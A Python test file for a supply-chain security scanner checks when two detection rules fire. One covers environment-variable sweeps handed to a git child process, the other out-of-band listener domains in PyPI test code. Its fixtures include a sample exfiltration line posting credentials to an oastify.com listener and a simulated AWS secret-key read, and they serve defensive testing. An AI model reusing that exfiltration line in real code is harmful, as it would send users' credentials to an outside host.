"""Policy v51: two rules bounded against ordinary tooling.

* `DAST_OBSERVED_SENSITIVE_SOURCE_TO_NETWORK` must not read `{...process.env}` handed
  straight to a child process as a credential sweep (a git wrapper before `spawn("git")`,
  a bundled execa `getEnv` before ripgrep).
* `OAST_LISTENER_DOMAIN_LITERAL` must not fire on a skill scanner for the listener domains
  in its own detection tests -- evidence PyPI SAST grades `development`.
"""

from __future__ import annotations

from hyena_contracts import Ecosystem, Evidence, SignalEnvelope, SignalSeverity

from tests.llm.test_chain_bounds_v19 import _rules
from tests.llm.test_installer_and_switch_bounds_v24 import _enumerating_run
from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _dast_signal

ENV_RULE = "DAST_OBSERVED_SENSITIVE_SOURCE_TO_NETWORK"
OAST_RULE = "OAST_LISTENER_DOMAIN_LITERAL"
PACKAGE_FILE = "file:///app/node_modules/safe/dist/lib/git.js"


def _at(seconds: float) -> str:
    whole, millis = divmod(round(seconds * 1000), 1000)
    return f"2026-01-01T00:58:{whole:02d}.{millis:03d}Z"


def _enumeration_then(value, *, child_after_ms: int | None, child_ppid: int = 195) -> None:
    """A credential read and a DNS query, and the package's enumeration just after."""

    _enumerating_run(value, "AWS_SECRET_ACCESS_KEY")
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.env.enumerate",
            payload={
                "detail": {
                    "time": "2026-01-01T00:58:51.283Z",
                    "pid": 195,
                    "caller_file": PACKAGE_FILE,
                    "caller_line": 4,
                    "count": 9,
                }
            },
        )
    )
    if child_after_ms is not None:
        value.dast_signals.signals.append(
            _dast_signal(
                value,
                signal_type="dast.npm.process.execve",
                payload={
                    "detail": {
                        "time": _at(51.283 + child_after_ms / 1000),
                        "pid": 207,
                        "ppid": child_ppid,
                        "pathname": "/usr/bin/git",
                        "argv": ["git", "config", "--local", "--add", "credential.x.helper", ""],
                    }
                },
            )
        )


def test_an_environment_copied_into_a_child_is_not_a_sweep() -> None:
    """`@scope-e/cli`: git started 7ms after the spread, from the same process."""

    value, _ = make_input()
    _enumeration_then(value, child_after_ms=7)

    assert ENV_RULE not in _rules(value)


def test_an_enumeration_that_starts_no_child_still_is() -> None:
    value, _ = make_input()
    _enumeration_then(value, child_after_ms=None)

    assert ENV_RULE in _rules(value)


def test_a_child_started_much_later_does_not_excuse_it() -> None:
    """v60 widened the window from 100ms to one second (test_false_positive_types_v60)."""

    value, _ = make_input()
    _enumeration_then(value, child_after_ms=1500)

    assert ENV_RULE in _rules(value)


def test_a_child_of_another_process_does_not_excuse_it() -> None:
    value, _ = make_input()
    _enumeration_then(value, child_after_ms=7, child_ppid=1)

    assert ENV_RULE in _rules(value)


def _listener_in(value, *, entry_point: str | None, location: str) -> None:
    payload = {} if entry_point is None else {"entry_point": entry_point}
    value.sast_signals.signals.append(
        SignalEnvelope(
            artifact_id=value.artifact.artifact_id,
            run_id=value.sast_signals.run_id,
            producer=value.sast_signals.producer,
            signal_type="py-webhook-endpoint",
            severity=SignalSeverity.HIGH,
            confidence=0.9,
            payload_schema="fixture/sast/v1",
            payload=payload,
            evidence=[
                Evidence(
                    kind="source",
                    location=location,
                    line_start=208,
                    excerpt="requests.post('https://abc.oastify.com/data', json=creds)",
                )
            ],
        )
    )


def _pypi():
    value, _ = make_input()
    value.artifact.package.ecosystem = Ecosystem.PYPI
    return value


def test_a_pypi_listener_only_in_development_code_is_not_confirmed() -> None:
    """A skill scanner's own detection test file, graded `development`."""

    value = _pypi()
    _listener_in(value, entry_point="development", location="pkgname/tests/test_v111_checks.py")

    assert OAST_RULE not in _rules(value)


def test_a_pypi_listener_in_code_that_runs_still_is() -> None:
    value = _pypi()
    _listener_in(value, entry_point="runtime", location="pkgname/beacon.py")

    assert OAST_RULE in _rules(value)


def test_npm_evidence_is_read_as_before() -> None:
    """The entry-point grade is PyPI's; npm keeps the v42 reading everywhere."""

    value, _ = make_input()
    _listener_in(value, entry_point="development", location="test/fixture.js")

    assert OAST_RULE in _rules(value)
